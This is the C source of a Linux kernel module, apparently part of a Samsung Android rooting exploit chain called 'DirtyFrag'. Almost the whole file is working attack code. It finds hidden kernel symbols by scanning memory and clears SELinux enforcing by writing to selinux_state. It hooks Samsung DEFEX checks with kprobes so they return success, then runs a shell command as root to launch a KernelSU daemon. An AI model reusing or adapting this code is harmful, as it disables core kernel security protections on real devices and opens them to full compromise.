#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/kmod.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/printk.h>
#include <linux/string.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("polygraphene");
MODULE_DESCRIPTION("DirtyFrag RMG Next handoff LKM");

/*
 * RMG Next passes the KernelSU manager package to insmod. Restrict it to package-name
 * characters before putting it into the shell command below.
 */
static char package_name[64] = "me.weishu.kernelsu";
module_param_string(package_name, package_name, sizeof(package_name), 0);

/* These paths must match UniversalRootRun.daemonPath() and the daemon's late-load. */
#define DAEMON_PATH "/data/user_de/0/dev.rushiranpise.rmgnext/ksud"
#define DAEMON_STAGE "/data/local/tmp/.ksud-stage"
#define DAEMON_LOG "/data/local/tmp/dfroot-ksud.log"

extern int sprint_symbol(char *buffer, unsigned long address);

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
typedef struct subprocess_info *(*usermodehelper_setup_t)(
	const char *path, char **argv, char **envp, gfp_t gfp_mask,
	int (*init)(struct subprocess_info *info, struct cred *new),
	void (*cleanup)(struct subprocess_info *info), void *data);
typedef int (*usermodehelper_exec_t)(struct subprocess_info *info, int wait);

static unsigned long (*kln_addr)(const char *name);

#define SCAN_STRIDE	4UL
#define SCAN_MAX	(4UL * 1024UL * 1024UL / SCAN_STRIDE) /* 1M iterations, 4 MB */

#ifdef CONFIG_SEC_R9Q_PROJECT
#if !defined(CONFIG_MACH_R9Q_EUR_OPENX) || !defined(CONFIG_SECURITY_SELINUX_DEVELOP)
#error Target SELinux layout has not been verified
#endif
/* Verified for SM-G990BXXSLIZH2: selinux_state.enforcing is at byte offset 1. */
#define SELINUX_ENFORCING_OFFSET 1
#else
#define SELINUX_ENFORCING_OFFSET 0
#endif

static int name_is(const char *buf, const char *want)
{
	int i;

	for (i = 0; want[i]; i++) {
		if (buf[i] != want[i])
			return 0;
	}
	/* Exact function start: name must be followed by "+0x0/". */
	return buf[i] == '+' && buf[i + 1] == '0' && buf[i + 2] == 'x' &&
	       buf[i + 3] == '0' && buf[i + 4] == '/';
}

static unsigned long get_sprint_symbol_address(void)
{
	unsigned long address;

	asm volatile("adrp %0, sprint_symbol; add %0, %0, :lo12:sprint_symbol"
		     : "=&r"(address));
	return address;
}

static unsigned long scan_one_dir(unsigned long start, int dir)
{
	static char buf[256];
	unsigned long address;
	unsigned long i;

	for (i = 0; i < SCAN_MAX; i++) {
		if (dir < 0) {
			if (start < (i + 1) * SCAN_STRIDE)
				break;
			address = start - (i + 1) * SCAN_STRIDE;
		} else {
			address = start + (i + 1) * SCAN_STRIDE;
		}
		memset(buf, 0, sizeof(buf));
		sprint_symbol(buf, address);
		if (name_is(buf, "kallsyms_lookup_name"))
			return address;
	}
	return 0;
}

static int package_name_is_safe(void)
{
	int i;

	for (i = 0; package_name[i]; i++) {
		char c = package_name[i];

		if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
		      (c >= '0' && c <= '9') || c == '.' || c == '_'))
			return 0;
	}
	return i > 0 && i < sizeof(package_name);
}

/* Samsung DEFEX blocks parts of the usermode-helper exec path on this device family. */
static int defex_pre_handler(struct kprobe *probe, struct pt_regs *regs)
{
	(void)probe;
	regs->regs[0] = 0;
	regs->pc = regs->regs[30];
	return 1;
}

static struct kprobe kp_user_exec = {
	.symbol_name = "task_defex_user_exec",
	.pre_handler = defex_pre_handler,
};
static struct kprobe kp_dc_path = {
	.symbol_name = "get_dc_target_dpath",
	.pre_handler = defex_pre_handler,
};

static int __init __attribute__((no_sanitize("cfi"))) dirtyfrag_init(void)
{
	char symbol[256];
	char command[512];
	char *argv[] = { "/system/bin/sh", "-c", command, NULL };
	static char *envp[] = {
		"HOME=/",
		"PATH=/sbin:/vendor/bin:/system/bin:/system/xbin",
		NULL,
	};
	unsigned long anchor = get_sprint_symbol_address();
	unsigned long found = 0;
	unsigned long selinux_state;
	unsigned long setup_addr;
	unsigned long exec_addr;
	usermodehelper_setup_t umh_setup;
	usermodehelper_exec_t umh_exec;
	struct subprocess_info *info;
	int probe_user_exec;
	int probe_dc_path;
	int ret;

	/* Self-check the direct CFI-safe anchor before scanning adjacent kernel text. */
	memset(symbol, 0, sizeof(symbol));
	sprint_symbol(symbol, anchor);
	if (!name_is(symbol, "sprint_symbol")) {
		pr_err("dirtyfrag: sprint_symbol anchor check failed (%s)\n", symbol);
		return -ENODEV;
	}

	/* Find kallsyms_lookup_name from the exported sprint_symbol anchor. */
	found = scan_one_dir(anchor, -1);
	if (!found)
		found = scan_one_dir(anchor, +1);
	if (!found) {
		pr_err("dirtyfrag: kallsyms_lookup_name not in scan window\n");
		return -ENODEV;
	}
	kln_addr = (kallsyms_lookup_name_t)found;

	selinux_state = kln_addr("selinux_state");
	if (!selinux_state) {
		pr_err("dirtyfrag: selinux_state unresolved\n");
		return -ENODEV;
	}

	if (!package_name_is_safe()) {
		pr_err("dirtyfrag: invalid package_name module parameter\n");
		return -EINVAL;
	}

	setup_addr = kln_addr("call_usermodehelper_setup");
	exec_addr = kln_addr("call_usermodehelper_exec");
	if (!setup_addr || !exec_addr) {
		pr_err("dirtyfrag: usermode-helper symbols missing (setup=%px exec=%px)\n",
		       (void *)setup_addr, (void *)exec_addr);
		return -ENOENT;
	}
	umh_setup = (usermodehelper_setup_t)setup_addr;
	umh_exec = (usermodehelper_exec_t)exec_addr;

	/* Keep the daemon available if late-load fails before consuming its stage copy. */
	ret = snprintf(command, sizeof(command),
		       "/system/bin/cp %s %s && /system/bin/chmod 0755 %s"
		       " && %s late-load --package-name %s > %s 2>&1"
		       " && /system/bin/touch /dev/dfm0 || /system/bin/touch /dev/dfm1",
		       DAEMON_PATH, DAEMON_STAGE, DAEMON_STAGE,
		       DAEMON_PATH, package_name, DAEMON_LOG);
	if (ret < 0 || ret >= sizeof(command)) {
		pr_err("dirtyfrag: late-load command did not fit\n");
		return -E2BIG;
	}

	info = umh_setup("/system/bin/sh", argv, envp, GFP_KERNEL, NULL, NULL, NULL);
	if (!info) {
		pr_err("dirtyfrag: usermodehelper_setup returned NULL\n");
		return -ENOMEM;
	}
	info->path = "/system/bin/sh";

	/* Change the target's SELinux state only after all handoff prerequisites are ready. */
	*(volatile unsigned char *)(selinux_state + SELINUX_ENFORCING_OFFSET) = 0;
	pr_info("dirtyfrag: SELinux enforcing cleared\n");

	probe_user_exec = register_kprobe(&kp_user_exec);
	probe_dc_path = register_kprobe(&kp_dc_path);
	if (probe_user_exec)
		pr_warn("dirtyfrag: DEFEX exec probe registration failed: %d\n", probe_user_exec);
	if (probe_dc_path)
		pr_warn("dirtyfrag: DEFEX path probe registration failed: %d\n", probe_dc_path);

	pr_info("dirtyfrag: staging daemon and invoking late-load for %s\n", package_name);
	ret = umh_exec(info, UMH_WAIT_PROC);
	if (kp_user_exec.addr)
		unregister_kprobe(&kp_user_exec);
	if (kp_dc_path.addr)
		unregister_kprobe(&kp_dc_path);
	if (ret)
		pr_err("dirtyfrag: usermodehelper_exec failed: %d\n", ret);
	else
		pr_info("dirtyfrag: late-load command returned successfully\n");

	/* The module's init side effects are complete; the exploit expects this to unload it. */
	return -E2BIG;
}

/* No module_exit: successful execution returns an error so the temporary module unloads. */
module_init(dirtyfrag_init);
